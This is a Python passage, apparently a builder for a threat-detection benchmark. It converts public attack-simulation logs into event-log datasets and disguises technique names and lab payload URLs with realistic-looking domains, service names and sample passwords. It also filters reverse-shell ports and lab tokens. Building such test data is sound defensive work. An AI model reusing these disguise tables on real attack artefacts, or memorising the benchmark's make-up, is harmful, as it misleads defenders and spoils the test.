from __future__ import annotations

import argparse
import base64
import contextlib
import hashlib
import json
import re
import shutil
import sys
import uuid
import zipfile
from collections import defaultdict
from collections.abc import Callable
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from scoring.score_predictions_v2 import evaluate_files
from submission_agent.parsers.registry import iter_normalized_events
from submission_agent.schema import NormalizedEvent, path_basename

EXTERNAL_SCENARIOS = REPO_ROOT / "data" / "external" / "scenarios"
OTRF_DIR = REPO_ROOT / "data" / "external" / "otrf"
BENCH_DEV_DIR = REPO_ROOT / "data" / "bench_dev"
BENCH_BLIND_DIR = REPO_ROOT / "data" / "bench_blind"
MANIFEST_PATH = REPO_ROOT / "data" / "bench_manifest.json"

OFFICIAL_ZEEK_FILES = frozenset(
    {
        "conn.json",
        "dhcp.json",
        "dns.json",
        "files.json",
        "http.json",
        "ocsp.json",
        "pe.json",
        "smtp.json",
        "ssl.json",
        "x509.json",
    }
)

OFFICIAL_HOST_FILES = frozenset(
    {
        "ecar.json",
        "windows_event_security.xml",
        "windows_event_sysmon.xml",
        "syslog.log",
        "web_access.log",
    }
)

FILTERED_WINSEC_EIDS = frozenset({4656, 4658, 4663, 4690, 5158})
FILTERED_SYSMON_EIDS = frozenset({12})
FILTERED_EVENT_TYPES = frozenset(
    {
        "WinSec:4656",
        "WinSec:4658",
        "WinSec:4663",
        "WinSec:4690",
        "WinSec:5158",
        "Sysmon:12",
    }
)

PRESERVED_SYSMON_EIDS = frozenset({1, 2, 3, 5, 8, 11, 17, 18, 19, 20, 21, 22})
PRESERVED_WINSEC_EIDS = frozenset(
    {1102, 4625, 4662, 4688, 4689, 4697, 4698, 4719, 4720, 4728, 4732, 4756, 4769, 5145, 5447}
)

OS_CONTAINER_BASENAMES = frozenset(
    {
        "svchost.exe",
        "explorer.exe",
        "services.exe",
        "lsass.exe",
        "system",
        "csrss.exe",
        "wininit.exe",
        "winlogon.exe",
        "smss.exe",
        "spoolsv.exe",
        "taskhostw.exe",
        "taskhost.exe",
        "sihost.exe",
        "runtimebroker.exe",
        "searchindexer.exe",
        "wmiprvse.exe",
        "dwm.exe",
        "conhost.exe",
        "systemd",
        "init",
        "cron",
        "crond",
        "sshd",
        "rsyslogd",
    }
)

SEED_PROCESS_TYPES = frozenset(
    {
        "Sysmon:1",
        "WinSec:4688",
        "eCAR:PROCESS:CREATE",
        "Sysmon:8",
        "Sysmon:10",
        "Sysmon:7",
        "Sysmon:11",
        "Sysmon:13",
        "Sysmon:17",
        "Sysmon:18",
        "Sysmon:22",
    }
)

LIFECYCLE_SYSMON_TYPES = frozenset(
    {
        "Sysmon:3",
        "Sysmon:5",
        "Sysmon:8",
        "Sysmon:11",
        "Sysmon:17",
        "Sysmon:18",
        "Sysmon:22",
    }
)

LIFECYCLE_ECAR_TYPES = frozenset(
    {
        "eCAR:PROCESS:TERMINATE",
        "eCAR:FILE:CREATE",
        "eCAR:FILE:WRITE",
        "eCAR:FILE:DELETE",
        "eCAR:FLOW:CONNECT",
    }
)

TERM_EVENT_TYPES = frozenset({"Sysmon:5", "WinSec:4689", "eCAR:PROCESS:TERMINATE"})

ZEEK_EXPAND_FILES = frozenset({"conn.json", "http.json", "ssl.json", "files.json", "pe.json", "x509.json"})

OTRF_SYSTEM_SKIP_KEYS = frozenset(
    {
        "@timestamp",
        "@version",
        "@metadata",
        "Channel",
        "Category",
        "Computer",
        "EventID",
        "EventReceivedTime",
        "EventRecordID",
        "EventTime",
        "EventType",
        "ExecutionProcessID",
        "ExecutionThreadID",
        "Hostname",
        "Keywords",
        "Level",
        "Message",
        "Opcode",
        "OpcodeValue",
        "ProcessID",
        "ProviderGuid",
        "RecordNumber",
        "Severity",
        "SeverityValue",
        "SourceModuleName",
        "SourceModuleType",
        "SourceName",
        "Task",
        "ThreadID",
        "TimeCreated",
        "Version",
        "host",
        "port",
        "tags",
    }
)

SANITIZE_REPLACEMENTS: tuple[tuple[str, str], ...] = (
    (
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1220/src/wmicscript.xsl",
        "https://cdn-updates-sync.net/assets/telemetry.xsl",
    ),
    (
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.005/src/mshta.sct",
        "https://cdn-updates-sync.net/assets/config.sct",
    ),
    ("C:\\Windows\\Temp\\ntds_T1003", "C:\\Windows\\Temp\\ntds_bak"),
    ("ntds_T1003", "ntds_bak"),
    ("MordorSchtask", "WinTelemetrySync"),
    ("mordorsvc", "svc_audit"),
    ("C:\\Users\\APT-Simulator\\Documents\\APTSimulator-master\\helpers", "C:\\ProgramData\\Cache"),
    ("C:\\Users\\APT-Simulator\\Documents\\APTSimulator-master", "C:\\ProgramData\\Cache"),
    ("APTSimulator-master", "Cache"),
    ("APT-Simulator", "svc_ops"),
    ("aptsimulator", "s3cr3tPass!"),
    ("claderavm", "svc_tunnel"),
    ("calderavm2023", "Tr!p9xQ2"),
    ("atomic testing", "WinRM-Health"),
    ("T1543.003 Test", "SvcHealthCheck"),
    ("PurpleSharp.exe  /t T1110.003,T1558.003,T1135,T1021.006", "NetDiagSvc.exe /m auth,kerberos,shares,winrm"),
    ("PurpleSharp.exe", "NetDiagSvc.exe"),
    ("T1110.003,T1558.003,T1135,T1021.006", "auth,kerberos,shares,winrm"),
)

LEAK_GUARD_TOKENS = (
    "T1003",
    "T1220",
    "T1218.005",
    "T1543.003",
    "T1110.003",
    "T1558.003",
    "AtomicTest",
    "APTSimulator",
    "MordorSchtask",
    "PurpleSharp",
    "claderavm",
    "calderavm2023",
    "atomic-red-team",
)

_XML_EVENT_RE = re.compile(r"<Event\b.*?</Event>", re.DOTALL)
_XML_SYSTIME_RE = re.compile(r"""SystemTime=['"]([^'"]+)['"]""")
_XML_COMPUTER_RE = re.compile(r"<Computer>([^<]+)</Computer>")
_XML_CHANNEL_RE = re.compile(r"<Channel>([^<]+)</Channel>")
_XML_EID_RE = re.compile(r"<EventID[^>]*>(\d+)</EventID>")
_XML_EVENTDATA_RE = re.compile(r"(<EventData\b[^>]*>)(.*?)(</EventData>)", re.DOTALL)


def det_pid(key: str) -> str:
    return "pr-" + hashlib.sha256(key.encode("utf-8")).hexdigest()[:24]


def det_uuid(key: str) -> str:
    return str(uuid.uuid5(uuid.NAMESPACE_DNS, key))


def xml_escape(text: str) -> str:
    return (
        text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
        .replace("'", "&apos;")
    )


def sanitize_text(text: str) -> str:
    out = text
    for old, new in SANITIZE_REPLACEMENTS:
        if old in out:
            out = out.replace(old, new)
    return out


def is_filtered_noise_xml(channel: str, event_id: int) -> bool:
    ch = channel.strip().lower()
    if ch == "security":
        return event_id in FILTERED_WINSEC_EIDS
    if "sysmon" in ch:
        return event_id in FILTERED_SYSMON_EIDS
    return False


def is_preserved_lifecycle_otrf(channel: str, event_id: int) -> bool:
    ch = channel.strip().lower()
    if ch == "security":
        return event_id in PRESERVED_WINSEC_EIDS
    if "sysmon" in ch:
        return event_id in PRESERVED_SYSMON_EIDS
    return False


def build_host_replacements(host_map: dict[str, str] | None) -> list[tuple[re.Pattern[str], str]]:
    if not host_map:
        return []
    pairs: dict[str, str] = {}
    domain_candidates: dict[str, set[str]] = defaultdict(set)
    for old_raw, new_raw in host_map.items():
        old_s = old_raw.strip()
        new_s = new_raw.strip()
        if not old_s or not new_s or old_s.lower() == new_s.lower():
            continue
        pairs[old_s] = new_s
        old_short = old_s.split(".", 1)[0]
        new_short = new_s.split(".", 1)[0]
        if old_short.lower() != new_short.lower() and len(old_short) >= 4:
            pairs.setdefault(old_short, new_short)
        if "." in old_s and "." in new_s:
            old_dom = old_s.split(".", 1)[1].lower()
            new_dom = new_s.split(".", 1)[1].lower()
            if old_dom != new_dom:
                domain_candidates[old_dom].add(new_dom)
    for old_dom, new_doms in domain_candidates.items():
        if len(new_doms) == 1:
            pairs.setdefault(old_dom, next(iter(new_doms)))
    ordered = sorted(pairs.items(), key=lambda kv: len(kv[0]), reverse=True)
    return [
        (re.compile(rf"(?<![A-Za-z0-9_-]){re.escape(old)}(?![A-Za-z0-9_-])", re.IGNORECASE), new)
        for old, new in ordered
    ]


def apply_host_replacements(text: str, replacements: list[tuple[re.Pattern[str], str]]) -> str:
    if not text or not replacements:
        return text
    out = text
    for pat, repl in replacements:
        out = pat.sub(repl, out)
    return out


def parse_ts_any(raw: Any) -> float | None:
    if raw is None:
        return None
    if isinstance(raw, (int, float)):
        val = float(raw)
        return val / 1000.0 if val > 1e12 else val
    s = str(raw).strip()
    if not s:
        return None
    try:
        val = float(s)
        return val / 1000.0 if val > 1e12 else val
    except ValueError:
        pass
    s_norm = s.replace("Z", "+00:00")
    if " " in s_norm and "T" not in s_norm:
        s_norm = s_norm.replace(" ", "T", 1)
    if "+" not in s_norm[10:] and "-" not in s_norm[10:]:
        s_norm += "+00:00"
    if "." in s_norm:
        head, tail = s_norm.split(".", 1)
        m = re.match(r"(\d+)(.*)", tail)
        if m:
            frac = m.group(1)[:6].ljust(6, "0")
            s_norm = f"{head}.{frac}{m.group(2)}"
    try:
        return datetime.fromisoformat(s_norm).timestamp()
    except ValueError:
        return None


def fmt_iso_ts(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=UTC).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def fmt_clf_ts(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=UTC).strftime("%d/%b/%Y:%H:%M:%S +0000")


def fmt_syslog_ts(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=UTC).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def is_official_relpath(rel_fp: str) -> bool:
    norm = rel_fp.replace("\\", "/")
    if not norm.startswith("data/"):
        return False
    parts = norm.split("/")
    if len(parts) == 3:
        fname = parts[2]
        return fname in OFFICIAL_HOST_FILES or fname in OFFICIAL_ZEEK_FILES
    return len(parts) == 4 and parts[2] == "bash_history" and parts[3].endswith(".bash_history")


def make_xml_event(
    *,
    channel: str,
    provider: str,
    event_id: int,
    ts: float,
    computer: str,
    record_id: int,
    fields: dict[str, str],
    exec_pid: int = 1000,
    level: int = 4,
    task: int = 1,
    keywords: str = "0x8000000000000000",
) -> str:
    data_parts = [
        f'<Data Name="{xml_escape(k)}">{xml_escape(v)}</Data>'
        for k, v in fields.items()
        if v is not None and str(v) != ""
    ]
    return (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System>"
        f'<Provider Name="{xml_escape(provider)}"/>'
        f"<EventID>{event_id}</EventID><Version>1</Version><Level>{level}</Level><Task>{task}</Task>"
        f"<Opcode>0</Opcode><Keywords>{xml_escape(keywords)}</Keywords>"
        f'<TimeCreated SystemTime="{fmt_iso_ts(ts)}"/>'
        f"<EventRecordID>{record_id}</EventRecordID><Correlation/>"
        f'<Execution ProcessID="{exec_pid}" ThreadID="512"/>'
        f"<Channel>{xml_escape(channel)}</Channel>"
        f"<Computer>{xml_escape(computer)}</Computer>"
        "</System>"
        f"<EventData>{''.join(data_parts)}</EventData>"
        "</Event>"
    )


def make_linux_ecar(
    *,
    ts: float,
    host: str,
    user: str,
    pid: int,
    ppid: int,
    image: str,
    cmd: str,
    parent_image: str = "/bin/bash",
    action: str = "CREATE",
    obj_type: str = "PROCESS",
    object_id: str | None = None,
    actor_id: str | None = None,
    extra_props: dict[str, Any] | None = None,
) -> str:
    oid = object_id or det_uuid(f"ecar:{host}:{pid}:{image}:{cmd}")
    aid = actor_id or det_uuid(f"ecar-actor:{host}:{ppid}:{parent_image}")
    props: dict[str, Any] = {
        "command_line": cmd,
        "image_path": image,
        "parent_image_path": parent_image,
        "logon_id": "0x3e7",
    }
    if extra_props:
        props.update(extra_props)
    rec = {
        "timestamp_ms": int(ts * 1000),
        "id": det_uuid(f"ecar-rec:{host}:{pid}:{ts:.6f}:{obj_type}:{action}:{cmd}"),
        "hostname": host,
        "object": obj_type,
        "action": action,
        "objectID": oid,
        "actorID": aid,
        "pid": pid,
        "tid": pid,
        "ppid": ppid,
        "principal": user or "root",
        "properties": props,
    }
    return json.dumps(rec, ensure_ascii=False, separators=(",", ":"))


def make_linux_bg_ecar(host: str, base_ts: float, count: int = 120) -> list[str]:
    cmds = (
        ("/usr/sbin/cron", "/bin/sh", "/bin/sh -c command -v debian-sa1 > /dev/null && debian-sa1 1 1", "root"),
        ("/bin/bash", "/usr/bin/systemctl", "systemctl status nginx", "ops"),
        ("/bin/bash", "/bin/df", "df -h /var/log", "ops"),
        ("/bin/bash", "/usr/bin/uptime", "uptime", "ops"),
        ("/bin/bash", "/bin/journalctl", "journalctl -n 20", "ops"),
        ("/usr/sbin/cron", "/usr/sbin/logrotate", "/usr/sbin/logrotate /etc/logrotate.conf", "root"),
    )
    out: list[str] = []
    for i in range(count):
        parent_img, img, cmd, user = cmds[i % len(cmds)]
        ts = base_ts + i * 17.5
        pid = 22000 + i
        ppid = 542 if parent_img.endswith("cron") else 1840
        oid = det_uuid(f"linux-bg:{host}:{pid}:{i}")
        aid = det_uuid(f"linux-bg-actor:{host}:{ppid}:{parent_img}")
        out.append(
            make_linux_ecar(
                ts=ts,
                host=host,
                user=user,
                pid=pid,
                ppid=ppid,
                image=img,
                cmd=cmd,
                parent_image=parent_img,
                action="CREATE",
                object_id=oid,
                actor_id=aid,
            )
        )
        out.append(
            make_linux_ecar(
                ts=ts + 0.4,
                host=host,
                user=user,
                pid=pid,
                ppid=ppid,
                image=img,
                cmd=cmd,
                parent_image=parent_img,
                action="TERMINATE",
                object_id=oid,
                actor_id=aid,
            )
        )
    return out


def otrf_obj_to_xml(
    obj: dict[str, Any],
    *,
    record_id: int,
    ts_offset: float = 0.0,
    host_override: str | None = None,
    host_replacements: list[tuple[re.Pattern[str], str]] | None = None,
    do_sanitize: bool = True,
) -> tuple[str, str, float, str] | None:
    ch_raw = str(obj.get("Channel") or "").strip()
    ch_low = ch_raw.lower()
    if ch_low == "microsoft-windows-sysmon/operational":
        channel = "Microsoft-Windows-Sysmon/Operational"
        stream = "windows_event_sysmon.xml"
        provider = str(obj.get("SourceName") or "Microsoft-Windows-Sysmon")
    elif ch_low == "security":
        channel = "Security"
        stream = "windows_event_security.xml"
        provider = str(obj.get("SourceName") or "Microsoft-Windows-Security-Auditing")
    else:
        return None

    eid_raw = obj.get("EventID")
    if eid_raw is None:
        return None
    try:
        eid = int(str(eid_raw))
    except ValueError:
        return None

    if is_filtered_noise_xml(channel, eid):
        return None

    ts = (
        parse_ts_any(obj.get("TimeCreated"))
        or parse_ts_any(obj.get("@timestamp"))
        or parse_ts_any(obj.get("EventTime"))
        or parse_ts_any(obj.get("UtcTime"))
        or 1700000000.0
    )
    ts = ts + ts_offset
    raw_host = str(obj.get("Hostname") or obj.get("Computer") or "HOST-01").strip() or "HOST-01"
    host = host_override or raw_host

    repls = host_replacements
    if repls is None and host_override and host_override.lower() != raw_host.lower():
        repls = build_host_replacements({raw_host: host_override})

    fields: dict[str, str] = {}
    for k, v in obj.items():
        if k in OTRF_SYSTEM_SKIP_KEYS or v is None:
            continue
        sval = json.dumps(v, ensure_ascii=False) if isinstance(v, (dict, list)) else str(v)
        if not sval:
            continue
        if do_sanitize:
            sval = sanitize_text(sval)
        if repls:
            sval = apply_host_replacements(sval, repls)
        fields[k] = sval

    if "UtcTime" in fields:
        fields["UtcTime"] = datetime.fromtimestamp(ts, tz=UTC).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]

    try:
        exec_pid = int(str(obj.get("ExecutionProcessID") or obj.get("ProcessID") or 1000), 0)
    except ValueError:
        exec_pid = 1000

    xml_str = make_xml_event(
        channel=channel,
        provider=provider,
        event_id=eid,
        ts=ts,
        computer=host,
        record_id=record_id,
        fields=fields,
        exec_pid=exec_pid,
    )
    return host, stream, ts, xml_str


def load_otrf_records(zip_name: str) -> list[dict[str, Any]]:
    zp = OTRF_DIR / zip_name
    out: list[dict[str, Any]] = []
    with zipfile.ZipFile(zp) as zf:
        for name in sorted(zf.namelist()):
            if not name.endswith(".json") or name.startswith("__MACOSX"):
                continue
            text = zf.read(name).decode("utf-8-sig", "replace")
            for raw in text.splitlines():
                raw = raw.strip()
                if not raw:
                    continue
                try:
                    obj = json.loads(raw)
                except json.JSONDecodeError:
                    continue
                if isinstance(obj, dict):
                    ch_low = str(obj.get("Channel") or "").lower()
                    if ch_low in ("microsoft-windows-sysmon/operational", "security"):
                        eid_raw = obj.get("EventID")
                        try:
                            eid = int(str(eid_raw))
                        except (TypeError, ValueError):
                            continue
                        if not is_filtered_noise_xml(ch_low, eid):
                            out.append(obj)
    return out


def _coerce_zeek_val(val: str, ztype: str) -> Any:
    if val in ("-", "(empty)"):
        return None
    if ztype in ("port", "count", "int"):
        try:
            return int(val)
        except ValueError:
            return val
    if ztype in ("time", "interval", "double"):
        try:
            return float(val)
        except ValueError:
            return val
    if ztype == "bool":
        return val.upper() == "T"
    if ztype.startswith(("vector[", "set[")):
        return val.split(",")
    return val


def load_otrf_zeek_zip(zip_name: str, *, ts_offset: float = 0.0) -> dict[str, list[dict[str, Any]]]:
    zp = OTRF_DIR / zip_name
    streams: dict[str, list[dict[str, Any]]] = defaultdict(list)
    with zipfile.ZipFile(zp) as zf:
        for name in sorted(zf.namelist()):
            if name.startswith("__MACOSX") or name.endswith("/"):
                continue
            stem = Path(name).stem
            target_file = f"{stem}.json"
            if target_file not in OFFICIAL_ZEEK_FILES:
                continue
            lines = zf.read(name).decode("utf-8-sig", "replace").splitlines()
            if not lines:
                continue
            first_nonempty = next((ln.strip() for ln in lines if ln.strip()), "")
            if first_nonempty.startswith("{"):
                for raw in lines:
                    raw = raw.strip()
                    if not raw:
                        continue
                    try:
                        obj = json.loads(raw)
                    except json.JSONDecodeError:
                        continue
                    rec: dict[str, Any] = {}
                    for k, v in obj.items():
                        if k.startswith("@"):
                            continue
                        nk = {
                            "id_orig_h": "id.orig_h",
                            "id_orig_p": "id.orig_p",
                            "id_resp_h": "id.resp_h",
                            "id_resp_p": "id.resp_p",
                        }.get(k, k)
                        rec[nk] = v
                    if "ts" in rec and isinstance(rec["ts"], (int, float)):
                        rec["ts"] = round(float(rec["ts"]) + ts_offset, 6)
                    streams[target_file].append(rec)
            else:
                fields: list[str] = []
                types: list[str] = []
                for raw in lines:
                    if raw.startswith("#fields"):
                        fields = raw.split("\t")[1:]
                    elif raw.startswith("#types"):
                        types = raw.split("\t")[1:]
                    elif raw.startswith("#") or not raw.strip():
                        continue
                    elif fields:
                        cols = raw.split("\t")
                        rec = {}
                        for idx, col in enumerate(cols):
                            if idx >= len(fields):
                                break
                            zt = types[idx] if idx < len(types) else "string"
                            cv = _coerce_zeek_val(col, zt)
                            if cv is not None:
                                rec[fields[idx]] = cv
                        if "ts" in rec and isinstance(rec["ts"], (int, float)):
                            rec["ts"] = round(float(rec["ts"]) + ts_offset, 6)
                        streams[target_file].append(rec)
    return streams


def normalize_zeek_conn_dict(obj: dict[str, Any], *, ts_offset: float = 0.0, uid_seed: str = "") -> dict[str, Any]:
    out: dict[str, Any] = {}
    for k, v in obj.items():
        if v in ("", "-", "(empty)", None):
            continue
        if k == "ts":
            ts_v = parse_ts_any(v)
            if ts_v is not None:
                out["ts"] = round(ts_v + ts_offset, 6)
        elif k in (
            "id.orig_p",
            "id.resp_p",
            "orig_pkts",
            "resp_pkts",
            "orig_bytes",
            "resp_bytes",
            "orig_ip_bytes",
            "resp_ip_bytes",
            "missed_bytes",
        ):
            try:
                out[k] = int(float(v))
            except (TypeError, ValueError):
                out[k] = v
        elif k == "duration":
            try:
                out[k] = round(float(v), 6)
            except (TypeError, ValueError):
                out[k] = v
        elif k in ("local_orig", "local_resp"):
            if isinstance(v, bool):
                out[k] = v
            else:
                out[k] = str(v).lower() in ("true", "t", "1")
        else:
            out[k] = v
    if "uid" not in out:
        h = hashlib.sha256(
            f"{uid_seed}:{out.get('ts')}:{out.get('id.orig_h')}:{out.get('id.resp_h')}:{out.get('id.resp_p')}".encode()
        ).hexdigest()[:17]
        out["uid"] = "C" + h
    return out


def _safe_float(raw: Any) -> float:
    try:
        return float(raw)
    except (TypeError, ValueError):
        return 0.0


class CleanPoolCache:
    def __init__(self) -> None:
        self._dapt_benign: dict[str, list[dict[str, Any]]] = {}
        self._winapt_benign: tuple[list[str], list[str]] | None = None
        self._cc_win_benign: dict[str, tuple[list[str], list[str]]] = {}
        self._apt29_day1: list[dict[str, Any]] | None = None
        self._apt29_day2: list[dict[str, Any]] | None = None

    def zeek_benign_slice(
        self,
        dataset: str,
        count: int,
        *,
        target_base_ts: float,
        max_orig_bytes: int = 500_000,
    ) -> list[str]:
        if dataset not in self._dapt_benign:
            d = EXTERNAL_SCENARIOS / dataset
            idx = json.loads((d / "Label_Index.json").read_text(encoding="utf-8"))
            lbl = json.loads((d / "Label.json").read_text(encoding="utf-8"))
            pos_lines = {idx[pid]["linenumber"] for pid in lbl["physical_id_set"] if pid in idx}
            conn_p = d / "data" / "network" / "conn.json"
            clean: list[dict[str, Any]] = []
            with conn_p.open("r", encoding="utf-8") as f:
                for ln, raw in enumerate(f, 1):
                    if ln not in pos_lines:
                        with contextlib.suppress(json.JSONDecodeError):
                            rec = json.loads(raw)
                            if str(rec.get("id.resp_p") or "") in {"4444", "4445", "6666", "1337", "31337"}:
                                continue
                            clean.append(rec)
            self._dapt_benign[dataset] = clean
        pool = [
            rec
            for rec in self._dapt_benign[dataset]
            if max(_safe_float(rec.get("orig_bytes")), _safe_float(rec.get("orig_ip_bytes"))) <= max_orig_bytes
        ]
        chosen = pool[:count]
        if not chosen:
            return []
        first_ts = parse_ts_any(chosen[0].get("ts")) or 1700000000.0
        offset = target_base_ts - first_ts
        return [
            json.dumps(
                normalize_zeek_conn_dict(rec, ts_offset=offset, uid_seed=f"{dataset}:{i}"),
                ensure_ascii=False,
                separators=(",", ":"),
            )
            for i, rec in enumerate(chosen)
        ]

    def winapt_benign_xml(self, *, host_name: str, target_base_ts: float) -> tuple[list[str], list[str]]:
        if self._winapt_benign is None:
            d = EXTERNAL_SCENARIOS / "windows-apt-2025-11-16-november" / "data" / "DESKTOP-FMI6MML"
            sysmon = _XML_EVENT_RE.findall((d / "windows_event_sysmon.xml").read_text(encoding="utf-8"))
            sec = _XML_EVENT_RE.findall((d / "windows_event_security.xml").read_text(encoding="utf-8"))
            self._winapt_benign = (sysmon, sec)
        sysmon_raw, sec_raw = self._winapt_benign
        return (
            shift_xml_blocks(sysmon_raw, host_name=host_name, target_base_ts=target_base_ts),
            shift_xml_blocks(sec_raw, host_name=host_name, target_base_ts=target_base_ts),
        )

    def cyberclear_win_xml(
        self, sample: str, *, host_name: str, target_base_ts: float, keep_fp_traps: bool
    ) -> tuple[list[str], list[str]]:
        if sample not in self._cc_win_benign:
            d = EXTERNAL_SCENARIOS / sample / "data" / "windows"
            sysmon = _XML_EVENT_RE.findall((d / "windows_event_sysmon.xml").read_text(encoding="utf-8"))
            sec = _XML_EVENT_RE.findall((d / "windows_event_security.xml").read_text(encoding="utf-8"))
            self._cc_win_benign[sample] = (sysmon, sec)
        sysmon_raw, sec_raw = self._cc_win_benign[sample]
        sec_clean: list[str] = []
        cc_lab_tokens = ("pktmon", "\\artifact\\", "exec-malware", "apt32", "donotcry")
        cc_dec_tokens = ("set-mppreference", "pktmonservice", "\\artifact\\", "exec-malware", "apt32", "donotcry")
        for blk in sec_raw:
            low = blk.lower()
            if any(t in low for t in cc_lab_tokens):
                continue
            if "-encodedcommand" in low:
                m_ec = re.search(r"-encodedcommand\s+([A-Za-z0-9+/=]+)", blk, re.IGNORECASE)
                if m_ec:
                    try:
                        dec = base64.b64decode(m_ec.group(1)).decode("utf-16le", errors="ignore").lower()
                    except Exception:
                        dec = ""
                    if any(t in dec for t in cc_dec_tokens):
                        continue
            tm = _XML_SYSTIME_RE.search(blk)
            if tm and tm.group(1).startswith("2021-"):
                continue
            em = _XML_EID_RE.search(blk)
            if em and em.group(1) in ("4720", "4732"):
                continue
            sec_clean.append(blk)
        sysmon_clean: list[str] = []
        for blk in sysmon_raw:
            low = blk.lower()
            if any(t in low for t in cc_lab_tokens):
                continue
            if "-encodedcommand" in low:
                m_ec = re.search(r"-encodedcommand\s+([A-Za-z0-9+/=]+)", blk, re.IGNORECASE)
                if m_ec:
                    try:
                        dec = base64.b64decode(m_ec.group(1)).decode("utf-16le", errors="ignore").lower()
                    except Exception:
                        dec = ""
                    if any(t in dec for t in cc_dec_tokens):
                        continue
            tm = _XML_SYSTIME_RE.search(blk)
            if tm and tm.group(1).startswith("2021-"):
                continue
            if not keep_fp_traps and ("encodedcommand" in low or "lsass.exe" in low or "microsoftedgeupdate" in low):
                continue
            sysmon_clean.append(blk)
        return (
            shift_xml_blocks(sysmon_clean, host_name=host_name, target_base_ts=target_base_ts),
            shift_xml_blocks(sec_clean, host_name=host_name, target_base_ts=target_base_ts),
        )

    def apt29_day1_records(self) -> list[dict[str, Any]]:
        if self._apt29_day1 is None:
            self._apt29_day1 = load_otrf_records("apt29_evals_day1_manual.zip")
        return self._apt29_day1

    def apt29_day2_records(self) -> list[dict[str, Any]]:
        if self._apt29_day2 is None:
            self._apt29_day2 = load_otrf_records("apt29_evals_day2_manual.zip")
        return self._apt29_day2

    def apt29_clean_host(
        self,
        host_prefix: str,
        *,
        limit: int,
        target_base_ts: float,
        host_override: str | None = None,
        host_map: dict[str, str] | None = None,
    ) -> tuple[list[str], list[str]]:
        sysmon: list[str] = []
        sec: list[str] = []
        recs = [
            obj
            for obj in self.apt29_day1_records()
            if str(obj.get("Hostname") or "").upper().startswith(host_prefix.upper())
        ]
        filtered: list[dict[str, Any]] = []
        for obj in recs:
            cmd = str(obj.get("CommandLine") or "").strip().lower()
            if cmd in ('"cmd"', "cmd", "cmd.exe"):
                continue
            filtered.append(obj)
        if len(filtered) > limit:
            step = len(filtered) / limit
            filtered = [filtered[int(i * step)] for i in range(limit)]
        if not filtered:
            return [], []
        first_ts = parse_ts_any(filtered[0].get("TimeCreated") or filtered[0].get("@timestamp")) or 1588388000.0
        offset = target_base_ts - first_ts
        merged_map: dict[str, str] = dict(host_map or {})
        if host_override:
            for o in filtered:
                rh = str(o.get("Hostname") or o.get("Computer") or "").strip()
                if rh:
                    merged_map.setdefault(rh, host_override)
        host_repls = build_host_replacements(merged_map) if merged_map else None
        for i, obj in enumerate(filtered, 1):
            conv = otrf_obj_to_xml(
                obj,
                record_id=i,
                ts_offset=offset,
                host_override=host_override,
                host_replacements=host_repls,
            )
            if conv is None:
                continue
            _, stream, _, xml_s = conv
            if stream == "windows_event_sysmon.xml":
                sysmon.append(xml_s)
            else:
                sec.append(xml_s)
        return sysmon, sec


def shift_xml_blocks(blocks: list[str], *, host_name: str | None, target_base_ts: float) -> list[str]:
    if not blocks:
        return []
    kept: list[str] = []
    orig_hosts: set[str] = set()
    for blk in blocks:
        cm = _XML_CHANNEL_RE.search(blk)
        em = _XML_EID_RE.search(blk)
        if cm and em:
            with contextlib.suppress(ValueError):
                if is_filtered_noise_xml(cm.group(1), int(em.group(1))):
                    continue
        if host_name:
            hm = _XML_COMPUTER_RE.search(blk)
            if hm and hm.group(1).strip():
                orig_hosts.add(hm.group(1).strip())
        kept.append(blk)
    if not kept:
        return []
    first_ts: float | None = None
    for blk in kept:
        m = _XML_SYSTIME_RE.search(blk)
        if m:
            first_ts = parse_ts_any(m.group(1))
            if first_ts is not None:
                break
    offset = (target_base_ts - first_ts) if first_ts is not None else 0.0
    repls = (
        build_host_replacements({oh: host_name for oh in orig_hosts if oh.lower() != host_name.lower()})
        if host_name and orig_hosts
        else []
    )
    out: list[str] = []
    for blk in kept:
        def _repl_time(match: re.Match[str]) -> str:
            t = parse_ts_any(match.group(1))
            if t is None:
                return match.group(0)
            return f'SystemTime="{fmt_iso_ts(t + offset)}"'

        nb = _XML_SYSTIME_RE.sub(_repl_time, blk, count=1)
        if host_name:
            nb = _XML_COMPUTER_RE.sub(f"<Computer>{xml_escape(host_name)}</Computer>", nb, count=1)
            if repls:
                nb = _XML_EVENTDATA_RE.sub(
                    lambda m: m.group(1) + apply_host_replacements(m.group(2), repls) + m.group(3),
                    nb,
                    count=1,
                )
        out.append(nb)
    return out


ZeekRuleFn = Callable[[str, dict[str, Any]], tuple[str, list[str]] | None]


def expand_attack_lifecycle(
    events: list[NormalizedEvent],
    zeek_raw_by_pid: dict[str, tuple[str, dict[str, Any]]],
    gold_map: dict[str, tuple[str, list[str]]],
    zeek_rules: list[ZeekRuleFn],
    step_order: list[str],
) -> tuple[dict[str, tuple[str, list[str]]], list[str]]:
    expanded: dict[str, tuple[str, list[str]]] = {
        pid: (step, list(tas)) for pid, (step, tas) in gold_map.items()
    }
    ordered_steps = list(step_order)

    def _assign(pid: str, step: str, tactics: list[str]) -> None:
        if step not in ordered_steps:
            ordered_steps.append(step)
        if pid not in expanded:
            expanded[pid] = (step, list(dict.fromkeys(tactics)))
        else:
            prev_step, prev_tas = expanded[pid]
            merged = list(dict.fromkeys([*prev_tas, *tactics]))
            expanded[pid] = (prev_step, merged)

    ev_by_id = {ev.physical_id: ev for ev in events}

    def _seed_tables() -> tuple[
        dict[tuple[str, str], tuple[str, list[str], str]],
        dict[tuple[str, str], tuple[str, list[str], str]],
        dict[tuple[str, str], list[tuple[float | None, str, bool, str, list[str]]]],
        dict[tuple[str, str], list[tuple[float | None, str, str, list[str]]]],
    ]:
        sysmon_guids: dict[tuple[str, str], tuple[str, list[str], str]] = {}
        ecar_oids: dict[tuple[str, str], tuple[str, list[str], str]] = {}
